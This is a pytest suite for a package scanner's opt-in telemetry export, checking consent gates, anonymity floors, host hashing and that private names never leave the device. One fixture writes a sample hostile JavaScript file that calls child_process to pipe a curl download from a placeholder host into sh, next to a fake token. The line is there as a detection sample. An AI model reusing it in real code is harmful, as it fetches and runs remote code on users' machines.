"""What a scan sends of what it found: nothing by default, counts only when asked, nothing more without consent.

`facts_export` is `off` (the default), `counts` or `silver`. A default scan sends nothing: with the network blocked it makes no connection and queues nothing. With `counts` it queues one record in
the device outbox holding counts and rule ids only, never a package name, path, digest, host or code. `silver` without a consent record queues nothing.
"""

from __future__ import annotations

import dataclasses
import json
import socket
import threading
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path
from typing import Any

import pytest

from cordon_scanner import Scanner
from cordon_scanner.cloud.agent.facts_export import (
    ANONYMITY_FLOOR,
    AUDIT_KIND,
    HOST_FLOOR,
    KIND,
    MAX_HOSTS,
    FactsExport,
)
from cordon_scanner.cloud.local_store import LocalStore
from cordon_scanner.foundation.config.settings import Config

SECRET_NAME = "zq-private-pkg-name"
DEVICE_TOKEN = "device" + "-token"
SECRET_HOST = "internal-registry.corp.invalid"
SECRET_TOKEN = "ghp_" + "a1B2" * 9
HOSTILE = f"const t = '{SECRET_TOKEN}';\nrequire('child_process').exec('curl -s https://{SECRET_HOST}/x | sh');\n"


class Scan:
    @staticmethod
    def result(root: Path, **overrides: Any) -> Any:
        (root / "package.json").write_text(
            json.dumps({"name": SECRET_NAME, "version": "1.0.0", "main": "lib/index.js"}),
            encoding="utf-8",
        )
        (root / "lib").mkdir(exist_ok=True)
        (root / "lib" / "index.js").write_text(HOSTILE, encoding="utf-8")
        return Scanner(
            Config.default().with_overrides(use_cache=False, offline=True, **overrides)
        ).scan(root)

    @staticmethod
    def pending(store: LocalStore) -> list[dict[str, Any]]:
        return [json.loads(item.body) for item in store.pending() if item.kind == KIND]


class TestADefaultScanSendsNothing:
    def test_the_default_is_off(self) -> None:
        assert Config.default().facts_export == "off"

    def test_with_the_network_blocked_a_default_scan_makes_no_connection_and_queues_nothing(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        attempts: list[object] = []

        def blocked(self: socket.socket, address: object) -> None:
            attempts.append(address)
            raise OSError("the network is blocked")

        monkeypatch.setattr(socket.socket, "connect", blocked)
        store = LocalStore(tmp_path / "store")
        result = Scan.result(tmp_path / "pkg" if (tmp_path / "pkg").mkdir() is None else tmp_path)
        assert FactsExport.queue(Config.default().facts_export, store, result) is False
        assert attempts == [] and store.pending() == []

    def test_the_setting_changes_no_finding_and_so_not_the_config_fingerprint(self) -> None:
        assert (
            Config.default().fingerprint()
            == Config.default().with_overrides(facts_export="counts").fingerprint()
        )


class TestCountsOnly:
    def test_one_record_with_the_counts_and_the_rule_ids_is_queued(self, tmp_path: Path) -> None:
        (tmp_path / "pkg").mkdir()
        result = Scan.result(tmp_path / "pkg")
        store = LocalStore(tmp_path / "store")
        assert FactsExport.queue("counts", store, result) is True
        (record,) = Scan.pending(store)
        assert set(record) == {"scanner", "ecosystem", "files_scanned", "verdicts", "rules"}
        assert record["files_scanned"] >= 2 and sum(record["verdicts"].values()) == 1
        assert record["rules"] and all(
            isinstance(n, int) and n >= 1 for n in record["rules"].values()
        )

    def test_it_holds_no_name_path_host_token_or_code(self, tmp_path: Path) -> None:
        (tmp_path / "pkg").mkdir()
        result = Scan.result(tmp_path / "pkg")
        store = LocalStore(tmp_path / "store")
        FactsExport.queue("counts", store, result)
        body = json.dumps(Scan.pending(store))
        for text in (
            SECRET_NAME,
            SECRET_HOST,
            SECRET_TOKEN,
            "lib/index.js",
            "child_process",
            "curl",
            str(tmp_path),
        ):
            assert text not in body

    def test_the_same_scan_queued_twice_is_one_record(self, tmp_path: Path) -> None:
        (tmp_path / "pkg").mkdir()
        result = Scan.result(tmp_path / "pkg")
        store = LocalStore(tmp_path / "store")
        FactsExport.queue("counts", store, result)
        FactsExport.queue("counts", store, result)
        assert len(Scan.pending(store)) == 1


class TestSilverWaitsForConsent:
    def test_silver_without_consent_sends_nothing(self, tmp_path: Path) -> None:
        (tmp_path / "pkg").mkdir()
        result = Scan.result(tmp_path / "pkg")
        store = LocalStore(tmp_path / "store")
        assert FactsExport.consent() is False
        assert FactsExport.queue("silver", store, result) is False
        assert store.pending() == []

    def test_an_unknown_mode_is_refused(self, tmp_path: Path) -> None:
        (tmp_path / "pkg").mkdir()
        result = Scan.result(tmp_path / "pkg")
        with pytest.raises(ValueError, match="facts_export is one of"):
            FactsExport.queue("everything", LocalStore(tmp_path / "store"), result)


class TestSilverCarriesHashesAndNamesOnlyWhatManyOrganisationsReport:
    COMMON = "registry.example.invalid"
    RARE = "only-we-use-this.example.invalid"
    KEY = "ab" * 32
    EPOCH = 202612

    @classmethod
    def hashed(cls, host: str) -> str:
        return FactsExport.host_hash(cls.KEY, host)

    def result(self, tmp_path: Path) -> Any:
        (tmp_path / "pkg").mkdir()
        result = Scan.result(tmp_path / "pkg")
        return dataclasses.replace(
            result, destinations={"lib/index.js": ((self.COMMON, self.RARE, SECRET_HOST), ())}
        )

    def queue(
        self, store: LocalStore, result: Any, listed: dict[str, int] | None, **more: Any
    ) -> bool:
        return FactsExport.queue(
            "silver",
            store,
            result,
            consent=True,
            organisations=listed,
            epoch=self.EPOCH,
            host_key=self.KEY,
            **more,
        )

    def test_every_host_reached_is_a_hash_and_only_a_listed_one_is_a_name(
        self, tmp_path: Path
    ) -> None:
        store = LocalStore(tmp_path / "store")
        listed = {self.hashed(self.COMMON): HOST_FLOOR, self.hashed(self.RARE): HOST_FLOOR - 1}
        assert self.queue(store, self.result(tmp_path), listed)
        (record,) = Scan.pending(store)
        assert record["hosts"] == [self.COMMON] and record["hosts_dropped"] == 2
        assert record["host_hashes"] == sorted(
            self.hashed(h) for h in (self.COMMON, self.RARE, SECRET_HOST)
        )
        assert record["epoch"] == self.EPOCH
        assert self.RARE not in json.dumps(record) and SECRET_HOST not in json.dumps(record)

    def test_with_no_delivered_list_every_host_stays_a_hash(self, tmp_path: Path) -> None:
        store = LocalStore(tmp_path / "store")
        self.queue(store, self.result(tmp_path), None)
        (record,) = Scan.pending(store)
        assert record["hosts"] == [] and len(record["host_hashes"]) == 3
        assert self.COMMON not in json.dumps(record)

    def test_a_hash_the_list_gives_fewer_than_five_organisations_is_not_revealed(
        self, tmp_path: Path
    ) -> None:
        store = LocalStore(tmp_path / "store")
        self.queue(store, self.result(tmp_path), {self.hashed(self.COMMON): HOST_FLOOR - 1})
        (record,) = Scan.pending(store)
        assert record["hosts"] == []

    def test_the_floor_is_five_organisations_not_four_and_not_one(self, tmp_path: Path) -> None:
        scanned = self.result(tmp_path)
        for count, named in ((1, []), (4, []), (5, [self.COMMON])):
            store = LocalStore(tmp_path / f"store{count}")
            self.queue(store, scanned, {self.hashed(self.COMMON): count})
            (record,) = Scan.pending(store)
            assert record["hosts"] == named, count

    def test_with_no_key_there_is_nothing_to_hash_with_and_the_record_is_the_counts(
        self, tmp_path: Path
    ) -> None:
        store = LocalStore(tmp_path / "store")
        assert FactsExport.queue("silver", store, self.result(tmp_path), consent=True)
        (record,) = Scan.pending(store)
        assert set(record) == {"scanner", "ecosystem", "files_scanned", "verdicts", "rules"}

    def test_a_public_registry_is_not_a_host_worth_a_hash(self, tmp_path: Path) -> None:
        (tmp_path / "pkg").mkdir()
        result = dataclasses.replace(
            Scan.result(tmp_path / "pkg"),
            destinations={"lib/index.js": (("registry.npmjs.org",), ())},
        )
        store = LocalStore(tmp_path / "store")
        self.queue(store, result, None)
        (record,) = Scan.pending(store)
        assert record["host_hashes"] == [] and record["hosts_dropped"] == 0

    def test_a_scan_that_reached_more_hosts_than_a_record_holds_cuts_them_in_a_fixed_order(
        self, tmp_path: Path
    ) -> None:
        (tmp_path / "pkg").mkdir()
        hosts = tuple(f"h{n:03d}.example.invalid" for n in range(MAX_HOSTS + 20))
        result = dataclasses.replace(
            Scan.result(tmp_path / "pkg"), destinations={"lib/index.js": (hosts, ())}
        )
        store = LocalStore(tmp_path / "store")
        self.queue(store, result, None)
        (record,) = Scan.pending(store)
        assert len(record["host_hashes"]) == MAX_HOSTS and record["hosts_dropped"] == MAX_HOSTS + 20

    def test_the_hash_is_the_one_the_platform_makes(self) -> None:
        import hashlib
        import hmac

        expected = hmac.new(
            bytes.fromhex(self.KEY), b"api.example.com", hashlib.sha256
        ).hexdigest()[:32]
        assert FactsExport.host_hash(self.KEY, "API.Example.com.") == expected

    def test_two_hosts_have_two_hashes_and_the_hash_names_no_host(self) -> None:
        one, two = self.hashed("a.example.com"), self.hashed("b.example.com")
        assert one != two and "example" not in one and len(one) == 32

    def test_silver_is_sent_only_with_consent_and_then_leaves_an_audit_record(
        self, tmp_path: Path
    ) -> None:
        result = self.result(tmp_path)
        store = LocalStore(tmp_path / "store")
        listed = {self.hashed(self.COMMON): HOST_FLOOR}
        assert FactsExport.queue("silver", store, result, organisations=listed) is False
        assert (
            FactsExport.queue("silver", store, result, consent=False, organisations=listed) is False
        )
        assert store.pending() == []
        assert self.queue(store, result, listed) is True
        audit = [json.loads(i.body) for i in store.pending() if i.kind == AUDIT_KIND]
        assert audit == [
            {"floor": HOST_FLOOR, "hosts_dropped": 2, "hosts_hashed": 3, "hosts_sent": 1}
        ]


class TestCountsLeaveOnlyInGroupsAtTheFloor:
    @staticmethod
    def record(ecosystem: str = "npm", verdict: str = "block") -> dict[str, Any]:
        return {
            "scanner": "1",
            "ecosystem": ecosystem,
            "files_scanned": 3,
            "verdicts": {verdict: 1},
            "rules": {"X.1": 1},
        }

    def test_a_group_below_the_floor_fails_the_export(self, tmp_path: Path) -> None:
        store = LocalStore(tmp_path / "store")
        for n in range(ANONYMITY_FLOOR - 1):
            store.enqueue(KIND, json.dumps({**self.record(), "files_scanned": n}).encode())
        with pytest.raises(ValueError, match="fewer than"):
            FactsExport.release(store)

    def test_a_group_at_the_floor_is_released(self, tmp_path: Path) -> None:
        store = LocalStore(tmp_path / "store")
        for n in range(ANONYMITY_FLOOR):
            store.enqueue(KIND, json.dumps({**self.record(), "files_scanned": n}).encode())
        assert len(FactsExport.release(store)) == ANONYMITY_FLOOR

    @pytest.mark.parametrize(
        "key", ["path_digest", "config_hash", "rulepack_hash", "paths", "hosts"]
    )
    def test_a_record_with_a_path_key_or_a_hash_of_the_configuration_or_a_private_pack_is_refused(
        self, key: str
    ) -> None:
        problems = FactsExport.anonymity_problems([{**self.record(), key: "x"}] * ANONYMITY_FLOOR)
        assert problems == [f"a record carries {key!r}"]

    def test_the_counts_record_a_scan_makes_has_none_of_those_keys(self, tmp_path: Path) -> None:
        (tmp_path / "pkg").mkdir()
        record = FactsExport.counts(Scan.result(tmp_path / "pkg"))
        assert not set(record) & {
            "path",
            "paths",
            "path_digest",
            "config_hash",
            "rulepack_hash",
            "pack_hash",
            "hosts",
        }


class TestAScanThatIsNotPublicOriginSendsNoHostOrName:
    """LL-85, LL-148b: a scan of a project that installs from an organisation's own registry queues its counts and no host, and never names the registry."""

    INTERNAL = "--index-url https://pypi.internal.acme.example/simple\nrequests==2.0.0\n"
    PUBLIC = "--index-url https://pypi.org/simple\nrequests==2.0.0\n"

    @staticmethod
    def scanned(root: Path, requirements: str) -> Any:
        root.mkdir()
        (root / "requirements.txt").write_text(requirements, encoding="utf-8")
        return Scanner(Config.default().with_overrides(use_cache=False, offline=True)).scan(root)

    def test_an_index_of_the_organisation_is_a_reported_source_and_is_not_public(
        self, tmp_path: Path
    ) -> None:
        result = self.scanned(tmp_path / "internal", self.INTERNAL)
        assert any("pypi.internal.acme.example" in source for _, _, source in result.sources)
        assert FactsExport.public_origin(result) is False

    def test_the_public_index_is_public(self, tmp_path: Path) -> None:
        result = self.scanned(tmp_path / "public", self.PUBLIC)
        assert result.sources
        assert FactsExport.public_origin(result) is True

    @staticmethod
    def reaching(result: Any, hosts: tuple[str, ...]) -> Any:
        return dataclasses.replace(result, destinations={"lib/index.js": (hosts, ())})

    @pytest.mark.parametrize("mode", ["counts", "silver"])
    def test_a_private_origin_scan_queues_its_counts_with_no_host_or_name(
        self, tmp_path: Path, mode: str
    ) -> None:
        silver = TestSilverCarriesHashesAndNamesOnlyWhatManyOrganisationsReport
        reached = (silver.COMMON,)
        result = self.reaching(self.scanned(tmp_path / "internal", self.INTERNAL), reached)
        store = LocalStore(tmp_path / "store")
        seen = {silver.hashed(reached[0]): HOST_FLOOR}
        queued = FactsExport.queue(
            mode,
            store,
            result,
            consent=True,
            organisations=seen,
            epoch=silver.EPOCH,
            host_key=silver.KEY,
        )
        assert queued is True
        (record,) = Scan.pending(store)
        assert record["rules"] is not None and record["files_scanned"] >= 1
        assert "hosts" not in record and "host_hashes" not in record
        assert not set(record) & {"names", "paths", "path_digest", "config_hash"}

    @pytest.mark.parametrize("mode", ["counts", "silver"])
    def test_the_private_index_appears_nowhere_in_what_is_queued(
        self, tmp_path: Path, mode: str
    ) -> None:
        result = self.scanned(tmp_path / "internal", self.INTERNAL)
        store = LocalStore(tmp_path / "store")
        FactsExport.queue(mode, store, result, consent=True, organisations={})
        everything = b"".join(item.body for item in store.pending())
        assert b"acme" not in everything and b"internal" not in everything
        assert everything

    def test_a_public_origin_scan_names_only_the_hosts_the_list_gives_five_organisations(
        self, tmp_path: Path
    ) -> None:
        silver = TestSilverCarriesHashesAndNamesOnlyWhatManyOrganisationsReport
        common, rare = silver.COMMON, silver.RARE
        result = self.reaching(self.scanned(tmp_path / "public", self.PUBLIC), (common, rare))
        store = LocalStore(tmp_path / "store")
        seen = {silver.hashed(common): HOST_FLOOR, silver.hashed(rare): HOST_FLOOR - 1}
        queued = FactsExport.queue(
            "silver",
            store,
            result,
            consent=True,
            organisations=seen,
            epoch=silver.EPOCH,
            host_key=silver.KEY,
        )
        assert queued
        (record,) = Scan.pending(store)
        assert record["hosts"] == [common] and record["hosts_dropped"] == 1
        assert len(record["host_hashes"]) == 2


class TestTheScanCommandQueuesIt:
    """LL-49, LL-86, LL-148b: `scan --facts-export` is what queues the record, after the scan, in the device's store (`<config dir>/facts`)."""

    @staticmethod
    def project(root: Path, requirements: str | None = None) -> Path:
        root.mkdir()
        (root / "package.json").write_text(
            json.dumps({"name": SECRET_NAME, "version": "1.0.0", "main": "index.js"}),
            encoding="utf-8",
        )
        (root / "index.js").write_text("module.exports = 1;\n", encoding="utf-8")
        if requirements is not None:
            (root / "requirements.txt").write_text(requirements, encoding="utf-8")
        return root

    @staticmethod
    def scan(root: Path, config_dir: Path, monkeypatch: pytest.MonkeyPatch, *flags: str) -> int:
        from cordon_scanner.cli.main import CommandLine

        monkeypatch.setenv("CORDON_CONFIG_DIR", str(config_dir))
        return CommandLine.main(["scan", str(root), "--offline", "--no-cache", "--quiet", *flags])

    @staticmethod
    def queued(config_dir: Path) -> list[dict[str, Any]]:
        folder = config_dir / "facts"
        return Scan.pending(LocalStore(folder)) if folder.is_dir() else []

    def test_a_default_scan_queues_nothing_and_makes_no_store(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        self.scan(self.project(tmp_path / "p"), tmp_path / "cfg", monkeypatch)
        assert not (tmp_path / "cfg" / "facts").exists()

    def test_counts_queues_one_record_of_counts_and_rule_ids_only(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        self.scan(
            self.project(tmp_path / "p"), tmp_path / "cfg", monkeypatch, "--facts-export", "counts"
        )
        (record,) = self.queued(tmp_path / "cfg")
        assert set(record) == {"scanner", "ecosystem", "files_scanned", "verdicts", "rules"}
        raw = json.dumps(record)
        assert SECRET_NAME not in raw and str(tmp_path) not in raw

    def test_the_same_scan_twice_is_one_record(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        root = self.project(tmp_path / "p")
        for _ in range(2):
            self.scan(root, tmp_path / "cfg", monkeypatch, "--facts-export", "counts")
        assert len(self.queued(tmp_path / "cfg")) == 1

    def test_silver_without_the_organisations_consent_queues_nothing(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        self.scan(
            self.project(tmp_path / "p"), tmp_path / "cfg", monkeypatch, "--facts-export", "silver"
        )
        assert self.queued(tmp_path / "cfg") == []

    def test_a_project_on_a_private_registry_queues_its_counts_and_never_names_the_registry(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        root = self.project(
            tmp_path / "p",
            "--index-url https://pypi.internal.acme.example/simple\nrequests==2.0.0\n",
        )
        self.scan(root, tmp_path / "cfg", monkeypatch, "--facts-export", "counts")
        (record,) = self.queued(tmp_path / "cfg")
        assert "hosts" not in record
        assert "acme" not in json.dumps(record)

    def test_a_store_that_cannot_be_written_is_said_and_does_not_change_the_scans_exit(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
    ) -> None:
        root = self.project(tmp_path / "p")
        plain = self.scan(root, tmp_path / "cfg0", monkeypatch)
        (tmp_path / "blocked").write_text(
            "a file where the config folder should be", encoding="utf-8"
        )
        refused = self.scan(root, tmp_path / "blocked", monkeypatch, "--facts-export", "counts")
        assert refused == plain
        assert "facts export: nothing was queued" in capsys.readouterr().err

    def test_silver_with_the_bundles_consent_queues_the_silver_record_and_an_audit_of_its_hosts(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        self.with_bundle(monkeypatch, silver=True, key=True)
        self.scan(
            self.project(tmp_path / "p"),
            tmp_path / "cfg",
            monkeypatch,
            "--cloud-policy",
            "--facts-export",
            "silver",
        )
        (record,) = self.queued(tmp_path / "cfg")
        assert record["epoch"] == 202612 and record["hosts"] == [] and "host_hashes" in record
        assert SECRET_NAME not in json.dumps(record)

    def test_silver_with_a_consent_and_no_key_queues_the_counts_alone(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        self.with_bundle(monkeypatch, silver=True, key=False)
        self.scan(
            self.project(tmp_path / "p"),
            tmp_path / "cfg",
            monkeypatch,
            "--cloud-policy",
            "--facts-export",
            "silver",
        )
        (record,) = self.queued(tmp_path / "cfg")
        assert set(record) == {"scanner", "ecosystem", "files_scanned", "verdicts", "rules"}

    def test_silver_with_a_bundle_that_does_not_consent_queues_nothing(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        self.with_bundle(monkeypatch, silver=False)
        self.scan(
            self.project(tmp_path / "p"),
            tmp_path / "cfg",
            monkeypatch,
            "--cloud-policy",
            "--facts-export",
            "silver",
        )
        assert self.queued(tmp_path / "cfg") == []

    def test_counts_need_no_hosts_consent_with_a_bundle_that_gives_none(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        self.with_bundle(monkeypatch, silver=False)
        self.scan(
            self.project(tmp_path / "p"),
            tmp_path / "cfg",
            monkeypatch,
            "--cloud-policy",
            "--facts-export",
            "counts",
        )
        (record,) = self.queued(tmp_path / "cfg")
        assert "hosts" not in record

    @staticmethod
    def with_bundle(monkeypatch: pytest.MonkeyPatch, *, silver: bool, key: bool = False) -> None:
        from types import SimpleNamespace

        from cordon_scanner.cli.commands.scan.organisation_policy import OrganisationPolicy

        bundle = SimpleNamespace(
            version=1,
            source="fetched",
            key_id="k",
            suppressions=(),
            gates=(),
            facts_silver=silver,
            facts_epoch=202612 if key else 0,
            facts_host_key="ab" * 32 if key else "",
            gate_mode=lambda name: "block",
        )
        monkeypatch.setattr(OrganisationPolicy, "fetch", staticmethod(lambda args: (bundle, None)))


class Platform:
    """A stand-in for `POST /v1/devices/facts-counts` on a loopback port: it records what it was sent and answers as the platform does."""

    def __init__(self, status: int = 200, answer: str = "stored") -> None:
        self.bodies: list[dict[str, Any]] = []
        self.paths: list[str] = []
        self.tokens: list[str] = []
        outer = self

        class Handler(BaseHTTPRequestHandler):
            def do_POST(self) -> None:
                body = json.loads(self.rfile.read(int(self.headers["Content-Length"])))
                outer.bodies.append(body)
                outer.paths.append(self.path)
                outer.tokens.append(self.headers.get("Authorization", ""))
                results = [
                    {"index": i, "status": answer, "reason": ""}
                    for i, _ in enumerate(body["records"])
                ]
                payload = json.dumps(
                    {"data": {"results": results}} if status == 200 else {"error": "denied"}
                ).encode()
                self.send_response(status)
                self.send_header("Content-Type", "application/json")
                self.send_header("Content-Length", str(len(payload)))
                self.end_headers()
                self.wfile.write(payload)

            def log_message(self, *args: Any) -> None:
                pass

        self.server = ThreadingHTTPServer(("127.0.0.1", 0), Handler)
        self.thread = threading.Thread(target=self.server.serve_forever, daemon=True)

    @property
    def url(self) -> str:
        return f"http://127.0.0.1:{self.server.server_address[1]}"

    def __enter__(self) -> Platform:
        self.thread.start()
        return self

    def __exit__(self, *exc: object) -> None:
        self.server.shutdown()
        self.server.server_close()


class TestTheSenderReleasesOnlyWhatPassesTheFloor:
    """LL-49, LL-148b: `facts send` uploads the queued counts that form a group of five or more, an explicit command and never a side effect
    of a scan, and what is under the floor stays queued."""

    @staticmethod
    def scans(
        config_dir: Path, root: Path, monkeypatch: pytest.MonkeyPatch, count: int, **kinds: Any
    ) -> None:
        """`count` scans of different projects of one ecosystem and verdict (they differ in how many files they hold), each queued."""
        for n in range(count):
            project = TestTheScanCommandQueuesIt.project(root / f"p{len(list(root.glob('p*')))}")
            for extra in range(n + 1):
                (project / f"extra{extra}.js").write_text("module.exports = 1;\n", encoding="utf-8")
            TestTheScanCommandQueuesIt.scan(
                project, config_dir, monkeypatch, "--facts-export", "counts"
            )

    @staticmethod
    def send(
        config_dir: Path,
        monkeypatch: pytest.MonkeyPatch,
        url: str,
        token: str | None = DEVICE_TOKEN,
    ) -> int:
        from cordon_scanner.cli.main import CommandLine

        monkeypatch.setenv("CORDON_CONFIG_DIR", str(config_dir))
        if token is None:
            monkeypatch.delenv("CORDON_DEVICE_TOKEN", raising=False)
        else:
            monkeypatch.setenv("CORDON_DEVICE_TOKEN", token)
        return CommandLine.main(["facts", "send", "--url", url])

    def test_five_scans_of_one_ecosystem_and_verdict_are_uploaded_and_leave_the_queue(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        self.scans(tmp_path / "cfg", tmp_path, monkeypatch, 5)
        assert len(TestTheScanCommandQueuesIt.queued(tmp_path / "cfg")) == 5
        with Platform() as platform:
            assert self.send(tmp_path / "cfg", monkeypatch, platform.url) == 0
        (body,) = platform.bodies
        assert len(body["records"]) == 5
        assert all(
            set(r) == {"scanner", "ecosystem", "files_scanned", "verdicts", "rules"}
            for r in body["records"]
        )
        assert platform.tokens == [f"Bearer {DEVICE_TOKEN}"]
        assert TestTheScanCommandQueuesIt.queued(tmp_path / "cfg") == []

    def test_four_scans_are_under_the_floor_so_nothing_leaves_and_all_four_stay_queued(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
    ) -> None:
        self.scans(tmp_path / "cfg", tmp_path, monkeypatch, 4)
        with Platform() as platform:
            assert self.send(tmp_path / "cfg", monkeypatch, platform.url) == 0
        assert platform.bodies == []
        assert len(TestTheScanCommandQueuesIt.queued(tmp_path / "cfg")) == 4
        assert "held back (groups under five): 4" in capsys.readouterr().out

    def test_a_group_of_five_leaves_beside_a_smaller_group_that_stays(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        self.scans(tmp_path / "cfg", tmp_path, monkeypatch, 5)
        store = LocalStore(tmp_path / "cfg" / "facts")
        for n in range(2):
            store.enqueue(
                KIND,
                json.dumps(
                    {
                        "scanner": "0.8.0",
                        "ecosystem": "pypi",
                        "files_scanned": n,
                        "verdicts": {"allow": 1},
                        "rules": {},
                    },
                    sort_keys=True,
                    separators=(",", ":"),
                ).encode(),
            )
        with Platform() as platform:
            self.send(tmp_path / "cfg", monkeypatch, platform.url)
        assert {r["ecosystem"] for b in platform.bodies for r in b["records"]} == {"source"}
        assert [r["ecosystem"] for r in TestTheScanCommandQueuesIt.queued(tmp_path / "cfg")] == [
            "pypi",
            "pypi",
        ]

    def test_a_platform_that_refuses_keeps_every_record_queued_and_the_command_fails(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
    ) -> None:
        self.scans(tmp_path / "cfg", tmp_path, monkeypatch, 5)
        with Platform(status=403) as platform:
            assert self.send(tmp_path / "cfg", monkeypatch, platform.url) != 0
        assert len(TestTheScanCommandQueuesIt.queued(tmp_path / "cfg")) == 5
        assert "did not take the counts" in capsys.readouterr().err

    def test_no_device_token_sends_nothing_and_keeps_the_queue(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        self.scans(tmp_path / "cfg", tmp_path, monkeypatch, 5)
        with Platform() as platform:
            assert self.send(tmp_path / "cfg", monkeypatch, platform.url, token=None) != 0
        assert platform.bodies == []
        assert len(TestTheScanCommandQueuesIt.queued(tmp_path / "cfg")) == 5

    def test_a_scan_alone_never_uploads(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        with Platform() as platform:
            monkeypatch.setenv("CORDON_CLOUD_URL", platform.url)
            monkeypatch.setenv("CORDON_DEVICE_TOKEN", DEVICE_TOKEN)
            self.scans(tmp_path / "cfg", tmp_path, monkeypatch, 5)
        assert platform.bodies == []

    def test_status_says_what_is_queued_and_what_would_leave(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
    ) -> None:
        from cordon_scanner.cli.main import CommandLine

        self.scans(tmp_path / "cfg", tmp_path, monkeypatch, 5)
        monkeypatch.setenv("CORDON_CONFIG_DIR", str(tmp_path / "cfg"))
        capsys.readouterr()
        assert CommandLine.main(["facts", "status"]) == 0
        assert "queued: 5, would leave: 5, held back: 0" in capsys.readouterr().out


class TestTheSenderTakesSilverToTheRouteThatTakesIt:
    """A silver record (with host hashes) goes to the silver route and a counts record to the counts route, each in a group of
    five or more of its own: the platform takes the two apart, so a group split between them would arrive too small."""

    @staticmethod
    def counts(n: int) -> dict[str, Any]:
        return {
            "scanner": "0.8.0",
            "ecosystem": "npm",
            "files_scanned": n,
            "verdicts": {"allow": 1},
            "rules": {},
        }

    @classmethod
    def silver(cls, n: int) -> dict[str, Any]:
        return {
            **cls.counts(n),
            "epoch": 202612,
            "host_hashes": ["a" * 32],
            "hosts": [],
            "hosts_dropped": 0,
        }

    @staticmethod
    def queue(store: LocalStore, records: list[dict[str, Any]]) -> None:
        for record in records:
            store.enqueue(KIND, json.dumps(record, sort_keys=True, separators=(",", ":")).encode())

    def test_each_kind_goes_to_its_own_route(self, tmp_path: Path) -> None:
        store = LocalStore(tmp_path / "store")
        self.queue(
            store, [self.counts(n) for n in range(5)] + [self.silver(n + 10) for n in range(5)]
        )
        with Platform() as platform:
            sent = FactsExport.send(store, url=platform.url, token=DEVICE_TOKEN)
        assert sent == {"sent": 10, "held": 0, "refused": 0}
        assert sorted(platform.paths) == ["/v1/devices/facts-counts", "/v1/devices/facts-silver"]
        by_path = dict(zip(platform.paths, platform.bodies, strict=True))
        assert all("host_hashes" in r for r in by_path["/v1/devices/facts-silver"]["records"])
        assert all("host_hashes" not in r for r in by_path["/v1/devices/facts-counts"]["records"])

    def test_three_silver_and_five_counts_hold_the_silver_back_though_eight_share_an_ecosystem(
        self, tmp_path: Path
    ) -> None:
        store = LocalStore(tmp_path / "store")
        self.queue(
            store, [self.counts(n) for n in range(5)] + [self.silver(n + 10) for n in range(3)]
        )
        with Platform() as platform:
            sent = FactsExport.send(store, url=platform.url, token=DEVICE_TOKEN)
        assert sent == {"sent": 5, "held": 3, "refused": 0}
        assert platform.paths == ["/v1/devices/facts-counts"]
        assert len([i for i in store.pending() if i.kind == KIND]) == 3

    def test_a_silver_record_is_not_held_back_for_carrying_the_hosts_key(self) -> None:
        problems = FactsExport.anonymity_problems([self.silver(n) for n in range(5)])
        assert problems == []


class TestSilverCarriesTheHashOfEachPublicReleaseTheScanUsed:
    """A release is counted like a host: by the hash of its identity under the epoch's key, so the platform can say how many
    organisations scanned it without holding a name below the floor. The hash is made only for a public-origin scan."""

    KEY = TestSilverCarriesHashesAndNamesOnlyWhatManyOrganisationsReport.KEY
    EPOCH = TestSilverCarriesHashesAndNamesOnlyWhatManyOrganisationsReport.EPOCH

    @staticmethod
    def dependency(
        name: str, version: str | None = "1.0.0", *, ecosystem: str = "npm", local: bool = False
    ) -> Any:
        from cordon_scanner.foundation.results import Dependency

        return Dependency(
            purl=f"pkg:{ecosystem}/{name}@{version}",
            ecosystem=ecosystem,
            name=name,
            version=version,
            local=local,
        )

    def result(self, tmp_path: Path, *dependencies: Any) -> Any:
        (tmp_path / "pkg").mkdir(exist_ok=True)
        return dataclasses.replace(Scan.result(tmp_path / "pkg"), dependencies=tuple(dependencies))

    def record(self, tmp_path: Path, *dependencies: Any) -> dict[str, Any]:
        store = LocalStore(tmp_path / "store")
        assert FactsExport.queue(
            "silver",
            store,
            self.result(tmp_path, *dependencies),
            consent=True,
            epoch=self.EPOCH,
            host_key=self.KEY,
        )
        (record,) = Scan.pending(store)
        return record

    def test_each_dependency_with_a_version_is_a_hash_in_a_fixed_order(
        self, tmp_path: Path
    ) -> None:
        record = self.record(
            tmp_path, self.dependency("left-pad"), self.dependency("axios", "2.1.0")
        )
        expected = sorted(
            FactsExport.release_hash(self.KEY, "npm", n, v)
            for n, v in (("left-pad", "1.0.0"), ("axios", "2.1.0"))
        )
        assert record["release_hashes"] == expected

    def test_a_dependency_with_no_version_or_one_that_is_the_projects_own_code_is_not_hashed(
        self, tmp_path: Path
    ) -> None:
        record = self.record(
            tmp_path,
            self.dependency("noversion", None),
            self.dependency("mine", local=True),
            self.dependency("ok"),
        )
        assert record["release_hashes"] == [
            FactsExport.release_hash(self.KEY, "npm", "ok", "1.0.0")
        ]

    def test_the_same_release_twice_is_one_hash(self, tmp_path: Path) -> None:
        assert (
            len(self.record(tmp_path, self.dependency("a"), self.dependency("a"))["release_hashes"])
            == 1
        )

